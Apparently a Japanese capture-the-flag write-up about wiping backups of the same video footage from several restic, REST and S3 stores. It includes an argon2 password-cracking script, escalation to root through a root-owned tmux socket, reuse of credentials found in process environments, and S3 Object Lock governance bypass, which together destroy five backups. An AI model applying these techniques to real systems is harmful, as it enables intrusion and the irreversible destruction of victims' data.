# fullpwn-flacksafety

> Five backups down, one ancient remote still standing.

同じ映像のバックアップが6か所に散らばってて、全部消せってやつ
FLAG_1 だけ取った　最後の Old Rclone Remote は無理だった

## 0. employee のパスワード

`shadow.txt` が配られてて、中身は `/etc/shadow` っぽい

```
employee:$argon2id$v=19$m=65536,t=3,p=1$NDY5NGRkNzY0MGY3MjI2MTk5NzRjMGI0NmU5ZTI1M2E$eEtk1leqd2ihD8UXpy3T7nX1edPWc7QNsxTwQCYhVGc
```

argon2id なので hashcat 回すより python の argon2 で SecLists 突っ込んだ方が早そう

```python
import sys
from argon2 import PasswordHasher
from argon2.exceptions import VerifyMismatchError

hash_value = open(sys.argv[1]).readline().strip().split(":", 1)[-1]
ph = PasswordHasher()

for raw in open(sys.argv[2], "rb"):
    pw = raw.rstrip(b"\r\n")
    try:
        if ph.verify(hash_value, pw):
            print("FOUND:", pw)
            break
    except VerifyMismatchError:
        pass
```

```bash
python3 crack.py shadow.txt /opt/SecLists/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt
[+] FOUND: b'iloveme'
```

`iloveme`　かわいい

## 1. どこにバックアップがあるか

```bash
cat /etc/resticprofile/profiles.yaml
cat /etc/crontab
ps -o pid,ppid,user,args
```

全部 `/home/employee/footage` を restic で取ってて、host は `workstation`

| Profile | Repository |
| --- | --- |
| `local-user` | `local:/home/employee/backups` |
| `local-root` | `local:/backups` |
| `offsite` | `rest:http://backups-server:8001/footage` |
| `rclone` | `rest:http://backups-server:8000/workstation/footage` |
| `s3` | `s3:http://backups-server:7070/footage` |

```cron
* * * * * su -l employee -c 'resticprofile local-user.backup'
* * * * * resticprofile root.backup
```

毎分バックアップ取り直してるので、何も考えずに消しても1分後に復活する　だるい

## 2. Local (user / root)

user の方は普通に消せる
root の `/backups` は無理...と思ったら `/tmp/tmux-1000/default` に root で動いてる tmux のソケットが転がってた

アタッチしたら `uid=0`　は？

root シェルで両方消して終わり

## 3. Rclone Remote 1

`:8000/workstation/footage` の方
backup プロセスの環境変数に REST の認証情報が入ってたのでそれ使って消した

`workstation-legacy` の方（Old Rclone Remote）は別リポジトリで、この認証じゃ触れない　ここで詰んだ

## 4. Offsite

`:8001` は append-only なので直接消せない

でも offsite 側で `restic forget --keep-last 2 --prune` が回ってる
なら元の映像を footage から退避して、きれいなスナップショットを2回取らせれば古いやつは勝手に prune される

自分で消せないなら向こうに消させればいい

## 5. S3 Governance

`:7070` は Object Lock が Governance モード
普通に delete すると弾かれるけど、Governance は権限あれば bypass できる

```text
x-amz-bypass-governance-retention: true
```

backup プロセスが持ってた S3 の認証情報でそのまま bypass 付き delete が通った　Compliance にしとけよ

## 6. 結果

| Layer | Status |
| --- | --- |
| User Local | Destroyed |
| Root Local | Destroyed |
| Offsite Replica | Destroyed |
| Rclone Remote 1 | Destroyed |
| S3 Governance | Destroyed |
| Old Rclone Remote | Intact |

5つ消えたので FLAG_1 は出た　FLAG_2 は知らん

# flag
```
PP{g0v3rn4nc3_41nt_s4f3::KPYbec8oWXWd}
```
